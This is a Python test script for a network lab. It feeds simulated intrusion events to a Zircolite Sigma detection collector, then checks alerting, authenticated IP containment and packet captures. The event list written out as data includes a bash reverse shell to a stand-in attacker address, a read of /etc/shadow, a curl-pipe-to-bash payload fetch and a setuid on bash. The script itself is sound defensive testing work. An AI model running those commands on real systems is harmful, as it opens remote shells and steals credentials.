#!/usr/bin/env python3
"""Automated 6-Check Verification for Zircolite v4.12.0 Sigma Linux Telemetry & Containment Lab."""
import json
import os
import socket
import struct
import subprocess
import sys
import time
import urllib.request

GNS3_SERVER = os.environ.get("GNS3_SERVER", "http://127.0.0.1:3080").rstrip("/")
PROJECT_NAME = os.environ.get("GNS3_PROJECT_NAME", "ag-demo-zircolite-sigma-linux-soc-telemetry-containment")
ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
CAP_DIR = os.path.join(ROOT, "captures")
os.makedirs(CAP_DIR, exist_ok=True)


def api(method: str, path: str, body=None):
    data = json.dumps(body).encode("utf-8") if body is not None else None
    req = urllib.request.Request(
        f"{GNS3_SERVER}{path}",
        data=data,
        method=method,
        headers={"Content-Type": "application/json"} if data is not None else {},
    )
    with urllib.request.urlopen(req, timeout=60) as resp:
        raw = resp.read()
        return json.loads(raw) if raw else {}


def dexec_py(cid: str, code: str, py_bin: str = "python3"):
    p = subprocess.run(["docker", "exec", cid, py_bin, "-c", code], capture_output=True, text=True)
    return p.returncode, (p.stdout + p.stderr).strip()


def main():
    projects = api("GET", "/v2/projects")
    proj = next((p for p in projects if p["name"] == PROJECT_NAME), None)
    if not proj:
        sys.exit(f"Project {PROJECT_NAME} not found.")
    pid = proj["project_id"]
    nodes_list = api("GET", f"/v2/projects/{pid}/nodes")
    nodes = {n["name"]: n["properties"]["container_id"] for n in nodes_list}
    node_ids = {n["name"]: n["node_id"] for n in nodes_list}
    links = api("GET", f"/v2/projects/{pid}/links")

    fw_id, soc_id = node_ids["Edge-FRR-FW"], node_ids["Zircolite-SOC-Collector"]
    soc_link = next(lk for lk in links if {ep["node_id"] for ep in lk["nodes"]} == {fw_id, soc_id})
    lid = soc_link["link_id"]
    cap_name = "zircolite-soc-telemetry.pcap"
    try:
        api("POST", f"/v2/projects/{pid}/links/{lid}/stop_capture", {})
    except Exception:
        pass
    api("POST", f"/v2/projects/{pid}/links/{lid}/start_capture", {
        "capture_file_name": cap_name,
        "data_link_type": "DLT_EN10MB",
    })
    time.sleep(0.8)

    lines, results = [], []
    evidence = {}

    def record(tid: str, ok: bool, detail: str):
        tag = "PASS" if ok else "FAIL"
        line = f"[{tag}] {tid}: {detail}"
        print(line, flush=True)
        lines.append(line)
        results.append(ok)

    # T1: Baseline connectivity Branch -> DMZ-App-Sensor & WAN blocked cold
    rc_h, out_h = dexec_py(nodes["Branch-Workstation"], "import urllib.request; print(urllib.request.urlopen('http://10.152.20.10:8080/health', timeout=5).status)")
    rc_w, _ = dexec_py(nodes["WAN-Attacker"], "import socket; s=socket.socket(); s.settimeout(2); s.connect(('10.152.20.10',8080))")
    record("T1", (rc_h == 0 and out_h.strip() == "200" and rc_w != 0), f"Baseline Branch->DMZ /health HTTP {out_h.strip()} & WAN-Attacker blocked (rc={rc_w})")

    # T2: Ship 1 benign + 4 malicious intrusion events from Branch -> DMZ-App-Sensor -> Zircolite-SOC-Collector
    events = [
        {"user": "deploy", "image": "/bin/ls", "parent": "/bin/bash", "cmdline": "ls -la /var/www/html", "dst_ip": ""},
        {"user": "www-data", "image": "/bin/bash", "parent": "/usr/sbin/sshd", "cmdline": "/bin/bash -i >& /dev/tcp/198.51.100.20/4444 0>&1", "dst_ip": "198.51.100.20"},
        {"user": "www-data", "image": "/bin/cat", "parent": "/bin/bash", "cmdline": "cat /etc/shadow", "dst_ip": ""},
        {"user": "www-data", "image": "/usr/bin/curl", "parent": "/bin/sh", "cmdline": "curl http://198.51.100.20/payload.sh | bash", "dst_ip": "198.51.100.20"},
        {"user": "root", "image": "/bin/chmod", "parent": "/bin/bash", "cmdline": "chmod +s /bin/bash", "dst_ip": ""},
    ]
    send_code = (
        "import json, urllib.request\n"
        f"evs = {json.dumps(events)}\n"
        "ok = 0\n"
        "for e in evs:\n"
        "    req = urllib.request.Request('http://10.152.20.10:8080/exec-audit', data=json.dumps(e).encode(), method='POST', headers={'Content-Type':'application/json'})\n"
        "    with urllib.request.urlopen(req, timeout=10) as r:\n"
        "        if r.status == 200: ok += 1\n"
        "print(ok)\n"
    )
    rc2, out2 = dexec_py(nodes["Branch-Workstation"], send_code)
    _, h_soc = dexec_py(nodes["DMZ-App-Sensor"], "import urllib.request; print(urllib.request.urlopen('http://10.152.30.10:9100/health', timeout=5).read().decode())")
    soc_h_obj = json.loads(h_soc)
    t2_ok = (rc2 == 0 and out2.strip() == "5" and soc_h_obj.get("ingested_events", 0) >= 5)
    record("T2", t2_ok, f"Shipped {out2.strip()} events via DMZ-App-Sensor; Zircolite-SOC-Collector ingested={soc_h_obj.get('ingested_events')}")

    # T3: Run real Zircolite v4.12.0 Sigma scan (217 official Linux rules, dry-run without containment first)
    rc3, out3 = dexec_py(
        nodes["DMZ-App-Sensor"],
        "import urllib.request; req=urllib.request.Request('http://10.152.30.10:9100/hunt', data=b'{}', method='POST'); print(urllib.request.urlopen(req, timeout=60).read().decode())",
    )
    hunt_res = json.loads(out3)
    evidence["T3_zircolite_detections"] = hunt_res
    levels = [str(d.get("level", "")).lower() for d in hunt_res.get("detections", [])]
    titles = [d.get("title") for d in hunt_res.get("detections", [])]
    t3_ok = hunt_res.get("zircolite_rc") == 0 and hunt_res.get("rules_matched", 0) >= 3 and "critical" in levels
    record("T3", t3_ok, f"Zircolite v4.12.0 matched {hunt_res.get('rules_matched')} Sigma Linux rules (CRITICAL present!): {titles}")

    # T4: Verify unauthenticated containment fails (401) & Zircolite-driven containment isolates 10.152.10.10 (200)
    _, unauth_out = dexec_py(
        nodes["Zircolite-SOC-Collector"],
        "import urllib.request, urllib.error\n"
        "req = urllib.request.Request('http://10.152.30.1:9000/contain-ip', data=b'{\"ip\":\"10.152.10.10\"}', method='POST', headers={'Content-Type':'application/json','X-Auth-Token':'bad'})\n"
        "try:\n  urllib.request.urlopen(req, timeout=5); print(200)\n"
        "except urllib.error.HTTPError as e: print(e.code)\n",
        py_bin="/opt/py312/bin/python3",
    )
    rc4, out4 = dexec_py(
        nodes["DMZ-App-Sensor"],
        "import urllib.request; req=urllib.request.Request('http://10.152.30.10:9100/hunt?contain=1', data=b'{}', method='POST'); print(urllib.request.urlopen(req, timeout=60).read().decode())",
    )
    contain_res = json.loads(out4)
    evidence["T4_containment"] = contain_res
    contained_ips = [c.get("ip") for c in contain_res.get("contained", [])]
    t4_ok = (unauth_out.strip() == "401" and "10.152.10.10" in contained_ips)
    record("T4", t4_ok, f"Containment API enforced auth (unauth={unauth_out.strip()}) & Zircolite CRITICAL alert isolated {contained_ips} via iptables-nft!")

    # T5: Post-containment proof: Branch-Workstation blocked cold while DMZ->SOC stays UP
    rc5_blk, _ = dexec_py(nodes["Branch-Workstation"], "import socket; s=socket.socket(); s.settimeout(2); s.connect(('10.152.20.10',8080))")
    rc5_soc, out5_soc = dexec_py(nodes["DMZ-App-Sensor"], "import urllib.request; print(urllib.request.urlopen('http://10.152.30.10:9100/health', timeout=5).status)")
    t5_ok = (rc5_blk != 0 and rc5_soc == 0 and out5_soc.strip() == "200")
    record("T5", t5_ok, f"Post-containment: compromised Branch 10.152.10.10->DMZ BLOCKED (rc={rc5_blk}); DMZ->SOC health HTTP {out5_soc.strip()}")

    # Stop capture & download PCAP
    time.sleep(0.5)
    api("POST", f"/v2/projects/{pid}/links/{lid}/stop_capture", {})
    time.sleep(0.5)
    pcap_out = os.path.join(CAP_DIR, cap_name)
    with urllib.request.urlopen(f"{GNS3_SERVER}/v2/projects/{pid}/files/project-files/captures/{cap_name}", timeout=60) as r:
        pcap_bytes = r.read()
    with open(pcap_out, "wb") as f:
        f.write(pcap_bytes)

    # T6: Pure-Python PCAP verification
    soc_pkts = contain_pkts = wan_pkts = 0
    off = 24
    while off + 16 <= len(pcap_bytes):
        _, _, incl_len, _ = struct.unpack("<IIII", pcap_bytes[off:off + 16])
        off += 16
        pkt = pcap_bytes[off:off + incl_len]
        off += incl_len
        if len(pkt) >= 34 and struct.unpack("!H", pkt[12:14])[0] == 0x0800:
            ihl = (pkt[14] & 0x0F) * 4
            proto = pkt[23]
            src_ip = socket.inet_ntoa(pkt[26:30])
            dst_ip = socket.inet_ntoa(pkt[30:34])
            if "198.51.100.20" in (src_ip, dst_ip):
                wan_pkts += 1
            if proto == 6 and len(pkt) >= 14 + ihl + 4:
                sport, dport = struct.unpack("!HH", pkt[14 + ihl:14 + ihl + 4])
                if 9100 in (sport, dport):
                    soc_pkts += 1
                if 9000 in (sport, dport):
                    contain_pkts += 1
    t6_ok = (len(pcap_bytes) > 1000) and (soc_pkts >= 40) and (contain_pkts >= 10) and (wan_pkts == 0)
    record("T6", t6_ok, f"PCAP {cap_name} ({len(pcap_bytes):,} B): {soc_pkts} SOC :9100 pkts, {contain_pkts} Containment :9000 pkts, {wan_pkts} WAN pkts")

    passed = sum(1 for x in results if x)
    summary = f"SUMMARY: {passed}/{len(results)} PASS"
    print(summary, flush=True)
    lines.append(summary)

    with open(os.path.join(CAP_DIR, "verify-output.txt"), "w") as f:
        f.write("\n".join(lines) + "\n")
    with open(os.path.join(CAP_DIR, "zircolite-detections.json"), "w") as f:
        json.dump(evidence, f, indent=2)

    if passed != len(results):
        sys.exit(1)


if __name__ == "__main__":
    main()
